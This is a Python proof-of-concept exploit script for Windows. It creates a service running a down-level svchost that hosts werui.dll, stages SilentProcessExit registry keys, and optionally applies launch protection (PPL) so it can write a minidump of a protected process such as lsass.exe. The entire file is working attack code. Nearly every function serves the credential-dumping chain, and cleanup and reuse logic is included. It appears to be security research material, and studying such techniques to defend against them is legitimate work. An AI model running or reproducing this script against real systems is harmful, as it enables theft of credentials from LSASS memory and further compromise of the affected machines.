r"""Admin->PPL minidump via werui.dll hosted in a down-level svchost.

  python poc_werui_oldsvchost.py --name lsass.exe --ppl
  python poc_werui_oldsvchost.py --pid <N> --ppl
  python poc_werui_oldsvchost.py --cleanup

See WRITEUP.md (Technique 1) for the mechanism.
"""
from __future__ import annotations

import argparse
import ctypes
import ctypes.wintypes as wt
import glob
import os
import subprocess
import sys
import time
import winreg


# ---------------------------------------------------------------- constants --
SVC_NAME    = "WerSpeSvcOld"
SVC_GROUP   = "WerSpeGrpOld"
DUMP_DIR    = r"C:\WerSpeDump"
SPE_ROOT    = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\SilentProcessExit"
SVCHOST_KEY = r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Svchost"

SERVICE_WIN32_SHARE_PROCESS = 0x00000020
SERVICE_DEMAND_START        = 0x00000003
SERVICE_ERROR_IGNORE        = 0x00000000
SERVICE_ALL_ACCESS          = 0x000F01FF
SC_MANAGER_ALL_ACCESS       = 0x000F003F
SERVICE_CONFIG_LAUNCH_PROTECTED = 12
SERVICE_LAUNCH_PROTECTED_WINDOWS_LIGHT = 2

advapi32 = ctypes.WinDLL("advapi32", use_last_error=True)
kernel32 = ctypes.WinDLL("kernel32", use_last_error=True)


# --------------------------------------------------------------- prototypes --
advapi32.OpenSCManagerW.restype = wt.SC_HANDLE
advapi32.OpenSCManagerW.argtypes = [wt.LPCWSTR, wt.LPCWSTR, wt.DWORD]
advapi32.CreateServiceW.restype = wt.SC_HANDLE
advapi32.CreateServiceW.argtypes = [
    wt.SC_HANDLE, wt.LPCWSTR, wt.LPCWSTR, wt.DWORD, wt.DWORD, wt.DWORD,
    wt.DWORD, wt.LPCWSTR, wt.LPCWSTR, ctypes.POINTER(wt.DWORD),
    wt.LPCWSTR, wt.LPCWSTR, wt.LPCWSTR,
]
advapi32.OpenServiceW.restype = wt.SC_HANDLE
advapi32.OpenServiceW.argtypes = [wt.SC_HANDLE, wt.LPCWSTR, wt.DWORD]
advapi32.StartServiceW.restype = wt.BOOL
advapi32.StartServiceW.argtypes = [wt.SC_HANDLE, wt.DWORD,
                                   ctypes.POINTER(wt.LPCWSTR)]
advapi32.DeleteService.restype = wt.BOOL
advapi32.DeleteService.argtypes = [wt.SC_HANDLE]
advapi32.CloseServiceHandle.restype = wt.BOOL
advapi32.CloseServiceHandle.argtypes = [wt.SC_HANDLE]
advapi32.ChangeServiceConfig2W.restype = wt.BOOL
advapi32.ChangeServiceConfig2W.argtypes = [wt.SC_HANDLE, wt.DWORD,
                                           ctypes.c_void_p]
advapi32.QueryServiceStatusEx.restype = wt.BOOL
advapi32.QueryServiceStatusEx.argtypes = [wt.SC_HANDLE, wt.DWORD,
                                          ctypes.c_void_p, wt.DWORD,
                                          ctypes.POINTER(wt.DWORD)]
advapi32.ControlService.restype = wt.BOOL
advapi32.ControlService.argtypes = [wt.SC_HANDLE, wt.DWORD, ctypes.c_void_p]


class SERVICE_LAUNCH_PROTECTED_INFO(ctypes.Structure):
    _fields_ = [("dwLaunchProtected", wt.DWORD)]


class SERVICE_STATUS_PROCESS(ctypes.Structure):
    _fields_ = [
        ("dwServiceType", wt.DWORD), ("dwCurrentState", wt.DWORD),
        ("dwControlsAccepted", wt.DWORD), ("dwWin32ExitCode", wt.DWORD),
        ("dwServiceSpecificExitCode", wt.DWORD), ("dwCheckPoint", wt.DWORD),
        ("dwWaitHint", wt.DWORD), ("dwProcessId", wt.DWORD),
        ("dwServiceFlags", wt.DWORD),
    ]


def _win_err(what: str) -> OSError:
    err = ctypes.get_last_error()
    return OSError(err, f"{what}: {ctypes.FormatError(err)} ({err})")


# ------------------------------------------------------------------ helpers --
def is_admin() -> bool:
    return bool(ctypes.windll.shell32.IsUserAnAdmin())


def script_dir() -> str:
    return os.path.dirname(os.path.abspath(__file__))


def find_old_svchost(explicit: str | None) -> str:
    """Locate the down-level svchost binary next to this script."""
    if explicit:
        p = os.path.abspath(explicit)
        if not os.path.isfile(p):
            raise FileNotFoundError(p)
        return p
    base = script_dir()
    for cand in ("22h2_svchost.exe", "svchost_22h2.exe",
                 "22h2_svchost.blob", "svchost.exe"):
        p = os.path.join(base, cand)
        if os.path.isfile(p):
            return p
    raise FileNotFoundError(
        "drop the 22H2 svchost binary next to this script "
        "(e.g. werui\\22h2_svchost.blob) or pass --svchost <path>")


def authenticode_info(path: str) -> None:
    """Best-effort signer report so PPL failures are interpretable."""
    try:
        out = subprocess.check_output(
            ["powershell", "-NoProfile", "-Command",
             f"$s=Get-AuthenticodeSignature -LiteralPath '{path}';"
             f"'{{0}}|{{1}}|{{2}}' -f $s.Status, "
             f"$s.SignerCertificate.Subject, $s.SignatureType"],
            text=True, stderr=subprocess.DEVNULL).strip()
        status, subj, sigtype = (out.split("|", 2) + ["", ""])[:3]
        print(f"[.] Authenticode: status={status} type={sigtype}")
        print(f"    signer={subj}")
        if status != "Valid":
            print("[!] signature not Valid on this host -> --ppl will be "
                  "rejected by CI (catalog for 22621 likely absent on "
                  "26100). Unprotected run is unaffected.")
    except Exception:
        pass


def pid_by_name(name: str) -> int:
    TH32CS_SNAPPROCESS = 0x2

    class PROCESSENTRY32W(ctypes.Structure):
        _fields_ = [
            ("dwSize", wt.DWORD), ("cntUsage", wt.DWORD),
            ("th32ProcessID", wt.DWORD),
            ("th32DefaultHeapID", ctypes.c_void_p),
            ("th32ModuleID", wt.DWORD), ("cntThreads", wt.DWORD),
            ("th32ParentProcessID", wt.DWORD),
            ("pcPriClassBase", wt.LONG), ("dwFlags", wt.DWORD),
            ("szExeFile", wt.WCHAR * 260),
        ]

    snap = kernel32.CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0)
    if snap == wt.HANDLE(-1).value:
        raise _win_err("CreateToolhelp32Snapshot")
    try:
        pe = PROCESSENTRY32W()
        pe.dwSize = ctypes.sizeof(pe)
        ok = kernel32.Process32FirstW(snap, ctypes.byref(pe))
        while ok:
            if pe.szExeFile.lower() == name.lower():
                return pe.th32ProcessID
            ok = kernel32.Process32NextW(snap, ctypes.byref(pe))
    finally:
        kernel32.CloseHandle(snap)
    raise RuntimeError(f"process not found: {name}")


def image_basename(pid: int) -> str:
    h = kernel32.OpenProcess(0x1000, False, pid)
    if not h:
        raise _win_err(f"OpenProcess({pid})")
    try:
        buf = ctypes.create_unicode_buffer(32768)
        sz = wt.DWORD(len(buf))
        if not kernel32.QueryFullProcessImageNameW(h, 0, buf, ctypes.byref(sz)):
            raise _win_err("QueryFullProcessImageNameW")
        return os.path.basename(buf.value)
    finally:
        kernel32.CloseHandle(h)


# ----------------------------------------------------------------- registry --
def stage_registry(target_exe: str) -> None:
    with winreg.CreateKeyEx(winreg.HKEY_LOCAL_MACHINE, SVCHOST_KEY,
                            0, winreg.KEY_SET_VALUE) as k:
        winreg.SetValueEx(k, SVC_GROUP, 0, winreg.REG_MULTI_SZ, [SVC_NAME])
    with winreg.CreateKeyEx(winreg.HKEY_LOCAL_MACHINE,
                            rf"{SPE_ROOT}\{target_exe}",
                            0, winreg.KEY_SET_VALUE) as k:
        winreg.SetValueEx(k, "ReportingMode",   0, winreg.REG_DWORD, 2)
        winreg.SetValueEx(k, "DumpType",        0, winreg.REG_DWORD, 2)
        winreg.SetValueEx(k, "LocalDumpFolder", 0, winreg.REG_EXPAND_SZ,
                          DUMP_DIR)
        winreg.SetValueEx(k, "IgnoreSelfExits", 0, winreg.REG_DWORD, 0)
    os.makedirs(DUMP_DIR, exist_ok=True)
    print(f"[+] HKLM staged: Svchost\\{SVC_GROUP}, "
          f"SilentProcessExit\\{target_exe}")


def stage_service_params() -> None:
    key = rf"SYSTEM\CurrentControlSet\Services\{SVC_NAME}\Parameters"
    with winreg.CreateKeyEx(winreg.HKEY_LOCAL_MACHINE, key,
                            0, winreg.KEY_SET_VALUE) as k:
        winreg.SetValueEx(k, "ServiceDll", 0, winreg.REG_EXPAND_SZ,
                          r"%SystemRoot%\System32\werui.dll")
        winreg.SetValueEx(k, "ServiceMain", 0, winreg.REG_SZ,
                          "WerUIReportSilentProcessExit")
        winreg.SetValueEx(k, "ServiceManifest", 0, winreg.REG_EXPAND_SZ,
                          r"%SystemRoot%\WindowsShell.Manifest")
        winreg.SetValueEx(k, "ServiceDllUnloadOnStop", 0,
                          winreg.REG_DWORD, 1)
    print(f"[+] HKLM staged: Services\\{SVC_NAME}\\Parameters")


def unstage_registry(target_exe: str | None) -> None:
    def _del(root: int, sub: str) -> None:
        try:
            winreg.DeleteKey(root, sub)
        except FileNotFoundError:
            pass
    def _delval(root: int, sub: str, val: str) -> None:
        try:
            with winreg.OpenKey(root, sub, 0, winreg.KEY_SET_VALUE) as k:
                winreg.DeleteValue(k, val)
        except FileNotFoundError:
            pass
    _delval(winreg.HKEY_LOCAL_MACHINE, SVCHOST_KEY, SVC_GROUP)
    _del(winreg.HKEY_LOCAL_MACHINE,
         rf"SYSTEM\CurrentControlSet\Services\{SVC_NAME}\Parameters")
    if target_exe:
        _del(winreg.HKEY_LOCAL_MACHINE, rf"{SPE_ROOT}\{target_exe}")


# ---------------------------------------------------------------------- SCM --
def _svc_host_pid(scm: int) -> int:
    svc = advapi32.OpenServiceW(scm, SVC_NAME, 0x0004)
    if not svc:
        return 0
    try:
        ssp = SERVICE_STATUS_PROCESS()
        needed = wt.DWORD(0)
        if advapi32.QueryServiceStatusEx(svc, 0, ctypes.byref(ssp),
                                         ctypes.sizeof(ssp),
                                         ctypes.byref(needed)):
            return ssp.dwProcessId
        return 0
    finally:
        advapi32.CloseServiceHandle(svc)


def _kill_pid(pid: int) -> bool:
    if not pid:
        return False
    h = kernel32.OpenProcess(0x00100001, False, pid)
    if not h:
        return False
    try:
        kernel32.TerminateProcess(h, 0)
        kernel32.WaitForSingleObject(h, 5000)
        return True
    finally:
        kernel32.CloseHandle(h)


def _wait_service_gone(scm: int, timeout_s: float = 15.0) -> bool:
    deadline = time.monotonic() + timeout_s
    while time.monotonic() < deadline:
        h = advapi32.OpenServiceW(scm, SVC_NAME, 0x0004)
        if not h:
            return ctypes.get_last_error() == 1060
        advapi32.CloseServiceHandle(h)
        time.sleep(0.2)
    return False


def _query_state(scm: int) -> tuple[int, int]:
    """Return (dwCurrentState, dwProcessId) or (0, 0)."""
    svc = advapi32.OpenServiceW(scm, SVC_NAME, 0x0004)
    if not svc:
        return 0, 0
    try:
        ssp = SERVICE_STATUS_PROCESS()
        needed = wt.DWORD(0)
        if advapi32.QueryServiceStatusEx(svc, 0, ctypes.byref(ssp),
                                         ctypes.sizeof(ssp),
                                         ctypes.byref(needed)):
            return ssp.dwCurrentState, ssp.dwProcessId
        return 0, 0
    finally:
        advapi32.CloseServiceHandle(svc)


def _wait_service_stopped(scm: int, timeout_s: float = 40.0) -> bool:
    """Poll until SERVICE_STOPPED; kill the host if it's wedged."""
    deadline = time.monotonic() + timeout_s
    killed = False
    while time.monotonic() < deadline:
        state, pid = _query_state(scm)
        if state in (0, 1):                       # gone / SERVICE_STOPPED
            return True
        if not killed and pid:
            # PPL grants PROCESS_TERMINATE to admin; this is the only way
            # to unwedge a host that never called SetServiceStatus.
            if _kill_pid(pid):
                print(f"[.] killed lingering host pid={pid} "
                      f"(state={state})")
            killed = True
        time.sleep(0.3)
    return False


def _reg_stage_service_core(binpath: str, ppl: bool) -> None:
    """Restage Services\\<name> directly; SCM re-reads it on next start."""
    key = rf"SYSTEM\CurrentControlSet\Services\{SVC_NAME}"
    with winreg.CreateKeyEx(winreg.HKEY_LOCAL_MACHINE, key,
                            0, winreg.KEY_SET_VALUE) as k:
        winreg.SetValueEx(k, "ImagePath", 0, winreg.REG_EXPAND_SZ, binpath)
        winreg.SetValueEx(k, "Type", 0, winreg.REG_DWORD,
                          SERVICE_WIN32_SHARE_PROCESS)
        winreg.SetValueEx(k, "Start", 0, winreg.REG_DWORD,
                          SERVICE_DEMAND_START)
        winreg.SetValueEx(k, "ErrorControl", 0, winreg.REG_DWORD,
                          SERVICE_ERROR_IGNORE)
        winreg.SetValueEx(k, "ObjectName", 0, winreg.REG_SZ, "LocalSystem")
        if ppl:
            winreg.SetValueEx(k, "LaunchProtected", 0, winreg.REG_DWORD,
                              SERVICE_LAUNCH_PROTECTED_WINDOWS_LIGHT)


def _purge_service(scm: int) -> None:
    """DeleteService if SCM allows; otherwise leave the key for reuse."""
    pid = _svc_host_pid(scm)
    svc = advapi32.OpenServiceW(scm, SVC_NAME, SERVICE_ALL_ACCESS)
    deleted = False
    if svc:
        ss = (wt.DWORD * 7)()
        advapi32.ControlService(svc, 1, ctypes.byref(ss))
        if advapi32.DeleteService(svc):
            deleted = True
        else:
            derr = ctypes.get_last_error()
            if derr == 1072:                      # already marked
                deleted = True
            else:
                print(f"[.] DeleteService -> {derr} "
                      f"({ctypes.FormatError(derr).strip()})")
        advapi32.CloseServiceHandle(svc)
    if _kill_pid(pid):
        print(f"[.] killed host pid={pid}")
    if deleted:
        if not _wait_service_gone(scm):
            print("[!] service still DELETE_PENDING after wait "
                  "(open handle elsewhere?)")
        return
    # SCM refused -> protected. Leave Services\<name> alone so reruns
    # work; just disarm Parameters so nothing can auto-load werui.
    try:
        winreg.DeleteKey(
            winreg.HKEY_LOCAL_MACHINE,
            rf"SYSTEM\CurrentControlSet\Services\{SVC_NAME}\Parameters")
    except FileNotFoundError:
        pass
    print("[.] SCM refused DeleteService on protected service; "
          "left record in place for reuse (clears on reboot).")


def create_service(binpath: str, ppl: bool) -> None:
    scm = advapi32.OpenSCManagerW(None, None, SC_MANAGER_ALL_ACCESS)
    if not scm:
        raise _win_err("OpenSCManagerW")
    try:
        svc = advapi32.CreateServiceW(
            scm, SVC_NAME, SVC_NAME, SERVICE_ALL_ACCESS,
            SERVICE_WIN32_SHARE_PROCESS, SERVICE_DEMAND_START,
            SERVICE_ERROR_IGNORE, binpath, None, None, None,
            "LocalSystem", None)
        if not svc:
            err = ctypes.get_last_error()
            if err == 1073:       # ERROR_SERVICE_EXISTS
                print(f"[.] service {SVC_NAME!r} exists -> reuse")
                if not _wait_service_stopped(scm):
                    raise RuntimeError("existing service never reached "
                                       "STOPPED")
                # SCM re-reads ImagePath/Type/ObjectName from the
                # registry on the next start even when its config API is
                # locked, so this is sufficient. LaunchProtected can only
                # ever go up; if a previous run set it, it stays set.
                _reg_stage_service_core(binpath, ppl)
                if not ppl:
                    print("[.] note: if a prior run set LaunchProtected, "
                          "SCM will keep it for this boot regardless.")
                print(f"[+] HKLM staged: Services\\{SVC_NAME} (reuse)")
                return
            if err == 1072:       # MARKED_FOR_DELETE
                print(f"[.] service {SVC_NAME!r} DELETE_PENDING -> wait")
                _kill_pid(_svc_host_pid(scm))
                if not _wait_service_gone(scm):
                    raise _win_err("CreateServiceW (DELETE_PENDING stuck)")
                svc = advapi32.CreateServiceW(
                    scm, SVC_NAME, SVC_NAME, SERVICE_ALL_ACCESS,
                    SERVICE_WIN32_SHARE_PROCESS, SERVICE_DEMAND_START,
                    SERVICE_ERROR_IGNORE, binpath, None, None, None,
                    "LocalSystem", None)
                if not svc:
                    raise _win_err("CreateServiceW")
                print(f"[+] service {SVC_NAME!r} recreated -> {binpath}")
            else:
                raise _win_err("CreateServiceW")
        else:
            print(f"[+] service {SVC_NAME!r} created -> {binpath}")
        try:
            if ppl:
                info = SERVICE_LAUNCH_PROTECTED_INFO(
                    SERVICE_LAUNCH_PROTECTED_WINDOWS_LIGHT)
                if not advapi32.ChangeServiceConfig2W(
                        svc, SERVICE_CONFIG_LAUNCH_PROTECTED,
                        ctypes.byref(info)):
                    raise _win_err("ChangeServiceConfig2W(LAUNCH_PROTECTED)")
                print("[+] LaunchProtected = WindowsLight (PPL)")
        finally:
            advapi32.CloseServiceHandle(svc)
    finally:
        advapi32.CloseServiceHandle(scm)


def start_service(argv: list[str]) -> None:
    scm = advapi32.OpenSCManagerW(None, None, SC_MANAGER_ALL_ACCESS)
    if not scm:
        raise _win_err("OpenSCManagerW")
    try:
        svc = advapi32.OpenServiceW(scm, SVC_NAME, SERVICE_ALL_ACCESS)
        if not svc:
            raise _win_err("OpenServiceW")
        try:
            arr_t = wt.LPCWSTR * len(argv)
            arr = arr_t(*argv)
            print(f"[*] StartServiceW({SVC_NAME!r}, {len(argv)}, "
                  f"{{{', '.join(argv)}}})")
            ok = advapi32.StartServiceW(svc, len(argv),
                                        ctypes.cast(arr,
                                                    ctypes.POINTER(wt.LPCWSTR)))
            if not ok:
                err = ctypes.get_last_error()
                if err == 1056:   # ALREADY_RUNNING
                    print("[.] StartServiceW -> 1056; waiting for STOPPED "
                          "then retrying")
                    _wait_service_stopped(scm)
                    ok = advapi32.StartServiceW(
                        svc, len(argv),
                        ctypes.cast(arr, ctypes.POINTER(wt.LPCWSTR)))
                    err = 0 if ok else ctypes.get_last_error()
                if ok:
                    print("[+] StartServiceW -> ok")
                elif err == 1053:
                    print("[.] StartServiceW -> 1053 (expected: no "
                          "SetServiceStatus; ServiceMain already executed)")
                elif err == 577:
                    print("[-] StartServiceW -> 577 "
                          "STATUS_INVALID_IMAGE_HASH: CI rejected the "
                          "down-level svchost for PPL (catalog not "
                          "installed on this OS). Retry without --ppl to "
                          "validate the code path.")
                else:
                    raise _win_err("StartServiceW")
            else:
                print("[+] StartServiceW -> ok")
        finally:
            advapi32.CloseServiceHandle(svc)
    finally:
        advapi32.CloseServiceHandle(scm)


def delete_service() -> None:
    scm = advapi32.OpenSCManagerW(None, None, SC_MANAGER_ALL_ACCESS)
    if not scm:
        return
    try:
        _purge_service(scm)
    finally:
        advapi32.CloseServiceHandle(scm)


def _wait_for_dumps(before: set[str],
                    timeout_s: float) -> list[tuple[str, int]]:
    poll = 0.5
    stable_polls = 4
    deadline = time.monotonic() + timeout_s
    new: set[str] = set()
    last: dict[str, int] = {}
    stable: dict[str, int] = {}
    while time.monotonic() < deadline:
        now = set(glob.glob(os.path.join(DUMP_DIR, "**", "*.dmp"),
                            recursive=True))
        new = now - before
        done = True
        for f in new:
            try:
                sz = os.path.getsize(f)
            except OSError:
                done = False
                continue
            if last.get(f) == sz:
                stable[f] = stable.get(f, 0) + 1
            else:
                stable[f] = 0
                last[f] = sz
            if stable[f] < stable_polls:
                done = False
        if new and done:
            break
        time.sleep(poll)
    return sorted((f, last.get(f, 0)) for f in new)


# --------------------------------------------------------- helper (-i / -t) --
def spawn_helper() -> tuple[subprocess.Popen, int, int]:
    code = ("import ctypes,os,sys;"
            "tid=ctypes.windll.kernel32.GetCurrentThreadId();"
            "sys.stdout.write(f'{os.getpid()} {tid}\\n');"
            "sys.stdout.flush();"
            "x=0\n"
            "while True: x+=1")
    p = subprocess.Popen([sys.executable, "-c", code],
                         stdout=subprocess.PIPE, text=True)
    line = p.stdout.readline().strip()
    hpid, htid = (int(t) for t in line.split())
    print(f"[+] helper: pid={hpid} tid={htid}")
    return p, hpid, htid


# --------------------------------------------------------------------- main --
def main() -> int:
    ap = argparse.ArgumentParser(
        description=__doc__, formatter_class=argparse.RawTextHelpFormatter)
    g = ap.add_mutually_exclusive_group()
    g.add_argument("--pid", type=int, help="target PID to dump (-e)")
    g.add_argument("--name", help="target image name, e.g. lsass.exe")
    g.add_argument("--cleanup", action="store_true",
                   help="remove service + registry and exit")
    ap.add_argument("--svchost", help="path to the 22H2 svchost.exe "
                    "(default: look next to this script)")
    ap.add_argument("--ppl", action="store_true",
                    help="set LaunchProtected=WindowsLight on the host")
    ap.add_argument("--keep", action="store_true",
                    help="leave service + registry in place afterwards")
    ap.add_argument("--timeout", type=float, default=45.0,
                    help="seconds to wait for the .dmp to appear")
    args = ap.parse_args()

    if not is_admin():
        print("[-] run elevated", file=sys.stderr)
        return 1

    if args.cleanup:
        delete_service()
        unstage_registry(None)
        print("[+] cleaned up")
        return 0

    if args.pid is None and args.name is None:
        ap.error("one of --pid / --name / --cleanup is required")

    old_svchost = find_old_svchost(args.svchost)
    print(f"[*] down-level svchost: {old_svchost}")
    authenticode_info(old_svchost)

    target_pid = args.pid if args.pid else pid_by_name(args.name)
    target_exe = image_basename(target_pid)
    print(f"[*] target: pid={target_pid} exe={target_exe!r}")

    # 22H2 svchost honours both -k and -s; -s pins to a single service so
    # the dispatcher table has exactly one entry regardless of group churn.
    binpath = f'"{old_svchost}" -k {SVC_GROUP} -s {SVC_NAME}'

    helper = None
    try:
        stage_registry(target_exe)
        create_service(binpath, args.ppl)
        stage_service_params()

        helper, hpid, htid = spawn_helper()
        time.sleep(0.3)

        svc_argv = [
            "-i", str(hpid),
            "-t", str(htid),
            "-e", str(target_pid),
            "-c", "0",
            "x",
        ]
        assert len(svc_argv) == 9

        before = set(glob.glob(os.path.join(DUMP_DIR, "**", "*.dmp"),
                               recursive=True))
        start_service(svc_argv)

        print(f"[*] polling {DUMP_DIR} for new *.dmp "
              f"(<= {args.timeout:.0f}s) ...")
        new = _wait_for_dumps(before, args.timeout)

        if new:
            for f, sz in new:
                print(f"[+] DUMP: {f}  ({sz:,} bytes)")
            rc = 0
        else:
            print("[-] no dump appeared. Check System event log for the "
                  f"{SVC_NAME!r} entry (exit code / signature error).")
            rc = 2
    finally:
        if helper:
            helper.kill()
            helper.wait(timeout=5)
        if not args.keep:
            delete_service()
            unstage_registry(target_exe)
    return rc


if __name__ == "__main__":
    sys.exit(main())
